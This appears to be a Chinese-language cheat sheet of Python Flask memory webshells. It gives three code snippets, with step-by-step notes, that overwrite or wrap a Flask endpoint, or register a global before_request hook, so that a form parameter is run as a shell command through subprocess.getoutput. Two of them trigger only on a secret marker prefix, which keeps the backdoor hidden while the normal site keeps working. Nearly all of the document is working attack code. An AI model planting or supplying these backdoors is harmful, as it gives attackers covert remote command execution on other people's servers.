# webshell

## python

### python flask

```py
# 原端点覆盖
app.view_functions.__setitem__('原端点', lambda: __import__('subprocess').getoutput(request.form['自定义参数']))
```
1. 覆盖映射
2. 访问端点，载荷使用自定义参数传递

```py
# 原端点包装
(lambda origin, myfunc, condition: 
    app.view_functions.__setitem__(
        '原端点', 
        lambda: (origin, myfunc)[condition()]()
    )
)(
    app.view_functions['原端点'],
    lambda: __import__('subprocess').getoutput(request.form['原参数'][标记长度:]),
    lambda: request.form['原参数'].startswith('自定义标记')
)
```
1. 取出原端点函数 `app.view_functions['原端点']`
2. 设置执行函数 `__import__('subprocess').getoutput()`
    - 使用参数值切片传递载荷 `request.form['原参数'][标记长度:]`

3. 设置分流条件 `request.form['原参数'].startswith('自定义标记')`
    - 使用原参数，根据参数值前缀区分。也可设置为自定义头部

4. 使用 if-else 或 0-1 索引函数 `(假-原函数, 真-执行函数)[分流条件]`


```py
# 全局预执行钩子
(lambda hook, myfunc, condition: 
    hook.append(
        lambda: (lambda: None, myfunc)[condition()]()
    )
)(
    app.before_request_funcs.setdefault(None, []),
    lambda: __import__('subprocess').getoutput(request.form['code'][6:]),
    lambda: getattr(request.form, 'get')('code', '').startswith('mymark')
)
```
1. `app.before_request_funcs.setdefault(None, [])` 获取当前全局钩子列表，或空，`None` 为全局钩子列表
2. 设置执行函数
3. 设置分流条件，使用表单字典的 `get` 安全访问参数：设置默认值使得之后的字符串方法访问无异常
